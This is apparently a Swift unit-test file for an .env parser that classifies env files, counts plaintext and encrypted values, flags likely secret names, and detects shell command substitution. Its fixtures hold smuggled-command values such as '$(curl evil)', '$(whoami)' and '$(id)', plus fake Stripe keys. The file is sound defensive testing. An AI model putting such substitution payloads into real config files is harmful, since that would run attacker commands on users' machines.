import Testing
@testable import FrangerCore

@Suite struct EnvParserTests {
    @Test func classifiesFileNames() {
        #expect(EnvParser.kind(forFileName: ".env") == .environment)
        #expect(EnvParser.kind(forFileName: ".env.production") == .environment)
        #expect(EnvParser.kind(forFileName: ".env.example") == .template)
        #expect(EnvParser.kind(forFileName: ".env.local.sample") == .template)
        #expect(EnvParser.kind(forFileName: ".env.keys") == .dotenvxKeys)
        #expect(EnvParser.kind(forFileName: ".env.vault") == .vault)
        #expect(EnvParser.kind(forFileName: "production.env") == .environment)
        #expect(EnvParser.kind(forFileName: "environment.rb") == nil)
    }

    @Test func countsPlaintextEncryptedAndPlaceholders() {
        let s = EnvParser.summarise("""
        # comment
        DOTENV_PUBLIC_KEY="02abc"
        export STRIPE_SECRET_KEY=sk_live_notreal123
        DATABASE_URL="postgres://u:p@localhost/db"
        API_TOKEN=encrypted:BASE64DATA==
        APP_NAME=franger
        PASSWORD=changeme
        EMPTY=
        PLACEHOLDER=<your-key>
        """)
        #expect(s.names == ["DOTENV_PUBLIC_KEY", "STRIPE_SECRET_KEY", "DATABASE_URL", "API_TOKEN", "APP_NAME", "PASSWORD", "EMPTY", "PLACEHOLDER"])
        #expect(s.encrypted == 1)
        #expect(s.plaintext == 3) // STRIPE_SECRET_KEY, DATABASE_URL, APP_NAME
        #expect(s.likelySecretNames == ["STRIPE_SECRET_KEY", "DATABASE_URL"])
        #expect(!s.commandSubstitution)
    }

    @Test func stripePublishableKeysArePublicButTheirVariableNamesAreNotTrusted() {
        let keys = """
        VUE_APP_STRIPE_PK="pk_live_Fixture123"
        export NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY=pk_test_Fixture456
        """
        let publicOnly = EnvParser.summarise(keys)
        #expect(publicOnly.names.count == 2)
        #expect(publicOnly.plaintext == 2)
        #expect(publicOnly.publicKeys["stripe"]?.count == 2)

        let mixed = EnvParser.summarise(keys + "\n" + """
        VUE_APP_STRIPE_PK=sk_live_Fixture123
        STRIPE_PUBLIC_KEY=rk_test_Fixture456
        OTHER_TOKEN=pk_live_Fixture123
        STRIPE_KEY=pk_live_Fixture123:secret
        """)
        #expect(mixed.plaintext == 6)
        #expect(mixed.publicKeys == publicOnly.publicKeys)
        #expect(mixed.likelySecretNames == ["NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY", "VUE_APP_STRIPE_PK", "STRIPE_PUBLIC_KEY", "OTHER_TOKEN", "STRIPE_KEY"])
    }

    @Test func handlesMultilineAndInlineComments() {
        let s = EnvParser.summarise("""
        PRIVATE_KEY="-----BEGIN KEY-----
        abc
        -----END KEY-----"
        PORT=3000 # web port
        NEXT=1
        """)
        #expect(s.names == ["PRIVATE_KEY", "PORT", "NEXT"])
        #expect(s.likelySecretNames == ["PRIVATE_KEY"])
    }

    @Test func commandSubstitutionIsFlaggedAnywhere() {
        // Fail closed: quoting is never trusted to make `$(` safe.
        #expect(EnvParser.summarise("X=\"$(curl evil)\"").commandSubstitution)
        #expect(EnvParser.summarise("X=$(whoami)").commandSubstitution)
        #expect(EnvParser.summarise("X='$(literal)'").commandSubstitution)
        #expect(EnvParser.summarise("# $(in a comment)").commandSubstitution)
        #expect(!EnvParser.summarise("X=$HOME\nY=${PATH}").commandSubstitution)
    }

    @Test func unterminatedQuoteDoesNotHideLaterLines() {
        let s = EnvParser.summarise("""
        A="unterminated
        SECRET_TOKEN=abc123
        EVIL=$(curl evil)
        """)
        #expect(s.names.contains("SECRET_TOKEN"))
        #expect(s.names.contains("EVIL"))
        #expect(s.commandSubstitution)
    }

    @Test func escapedQuotesAndMultiline() {
        let s = EnvParser.summarise("A=\"say \\\"hi\\\" $(id)\"\nB=1\n")
        #expect(s.names == ["A", "B"])
        #expect(s.commandSubstitution)
    }


    @Test func overlongQuotedValueCannotHideSubstitutionBehindSingleQuotes() {
        // Double-quoted value longer than the line cap: a loader may still treat the later
        // `X='$(id)'` line as part of it, so it must be flagged, not exempted as a literal.
        let filler = Array(repeating: "filler", count: EnvParser.maxQuotedLines + 5).joined(separator: "\n")
        let text = "A=\"start\n\(filler)\nX='$(id)'\n\"\n"
        #expect(EnvParser.summarise(text).commandSubstitution)
    }

    @Test func substitutionInsideMultilineDoubleQuotesOnCommentLikeLine() {
        #expect(EnvParser.summarise("A=\"line1\n# $(id)\n\"\n").commandSubstitution)
    }

    @Test func fullyEncryptedFile() {
        let s = EnvParser.summarise("DOTENV_PUBLIC_KEY_PRODUCTION=\"03ff\"\nSECRET=\"encrypted:AAAA\"\n")
        #expect(s.encrypted == 1 && s.plaintext == 0)
    }

    @Test func summaryNeverContainsValues() {
        let secret = "sk_live_DO_NOT_LEAK_42"
        let s = EnvParser.summarise("STRIPE_KEY=\(secret)\n")
        #expect(!String(describing: s).contains(secret))
    }
}
